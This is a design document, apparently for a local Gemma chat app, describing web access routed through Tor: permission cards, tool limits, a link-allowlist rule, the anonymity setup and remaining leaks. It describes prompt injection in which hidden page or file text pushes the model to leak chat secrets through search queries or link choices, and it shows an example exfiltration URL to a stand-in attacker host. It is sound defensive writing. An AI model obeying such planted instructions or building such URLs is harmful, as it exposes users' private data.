# Web access

Gemma can search the web, read pages and look at pictures on those pages, to answer
with current data. Everything goes through **Tor**; nothing is ever fetched directly.

- **🌐 menu, per chat** (saved with the chat; for secret chats inside the vault):
  - **Off:** Gemma gets no web tools at all.
  - **Ask every time:** each search / page / picture shows a card with Allow / Deny;
    the search text can be edited before it goes out.
  - **Ask once per answer:** one Allow for the first requests of an answer.
  - **Auto:** no prompt for the first requests of an answer.
  - **Auto and Ask once still ask after pages are read.** As soon as Gemma has seen
    text from outside (search results, a page, a picture) every further search, page
    or picture in that answer gets its own Allow / Deny card, with the reason shown.
    If the chat has attached files, or an earlier answer in it used web results,
    this starts with the very first request. Reason: a page or file can hide
    instructions telling Gemma to put your chat into a search query, or to pick links
    whose choice spells out a secret; the card lets you see that before it leaves the
    laptop. In a clean chat, Auto runs only its first round of requests silently.
  - New normal chats start on **Ask once per answer**; new **secret chats start Off**.
  - Unanswered cards count as Deny after 5 minutes; locking the vault denies
    pending secret-chat cards.
- **Tools:** `web_search` (≤ 8 results via SearXNG), `read_page` (readable text,
  ≤ 6,000 chars, plus ≤ 10 images and ≤ 20 links listed), `view_image` (PNG/JPEG/GIF/WebP
  ≤ 10 MB, magic-byte checked, ≤ 3 per answer). ≤ 6 tool rounds per answer; pages
  ≤ 3 MB, ≤ 5 redirects, 30 s timeout.
- **Every request is listed** under the reply ("🌐 Used the web: …") with the exact
  queries and URLs, plus a **Sources** list.
- **Sources open in an in-app reader view** showing the text already fetched through
  Tor. The browser never loads the source site or its pictures ("Copy link" if you
  want to visit it yourself).

## Link rule

`read_page` and `view_image` only accept URLs (fragment ignored) that already appeared
in this chat's search results, in pages read in this chat (the page URL, its listed
links and images), or in **your own messages**. Anything else, such as an address
Gemma made up or one a page's hidden text told it to build
(`http://attacker/?q=<secret>`), is refused and shown as "link not allowed". This
holds in every mode, Auto included.

## Anonymity stack

- **Tor** (`private-web-tor`, SOCKS `127.0.0.1:9050`) and **SearXNG**
  (`private-web-searxng`, `127.0.0.1:8888`) run from `web-stack/` on their **own
  Docker network**, so other containers on the machine can't reach them. Ports are published on loopback only.
- The app fetches pages and pictures via `socks5h://` (DNS is resolved at the Tor
  exit, never locally) with a common Firefox user agent, `Accept-Language: en-US`,
  no cookies and no referrer. No direct-connection fallback: if Tor is down, the web
  step fails and Gemma answers without the web.
- **Per-chat circuits:** each chat's fetches use their own Tor circuit
  (`IsolateSOCKSAuth`, SOCKS username derived from a hash of the chat id), so two
  chats show different exit IPs and can't be linked by IP.
- **Per-search circuits:** SearXNG rotates through 32 SOCKS identities
  (`s0`…`s31`), so consecutive searches use different circuits;
  `MaxCircuitDirtiness 120` keeps circuits short-lived.
- **Secret chats:** queries, URLs, page text and tool results are stored only inside
  the encrypted vault and are never logged.

## What still leaks

- **Search query content goes to the search engines** (through Tor, so not with your
  IP). Whatever you or Gemma type into a search is readable by the engines and
  Tor exit; don't put names or secrets in a search.
- **Pages you read** see a Tor exit fetching them; the URL and which listed links
  Gemma chose are visible to the site.
- **Tor use is visible to your ISP** (they see Tor traffic, not its content or
  destinations).
- **Timing correlation:** someone who watches both your connection and the sites
  (or the search engines) can match request times. Tor doesn't defend against a
  global observer.
- **Unexpected errors while streaming a reply** are caught: the browser gets a generic
  "something went wrong" and only the exception class name is logged, never its text.
  A crash outside the reply stream could still print a chat URL (with the chat id, not
  message text) via uvicorn's error output.
- **SearXNG container logging is disabled on purpose** (`logging: driver: none` in
  `web-stack/docker-compose.yaml`): its engine-error warnings include the full search query.
- Exit relays can see and tamper with plain `http://` pages.
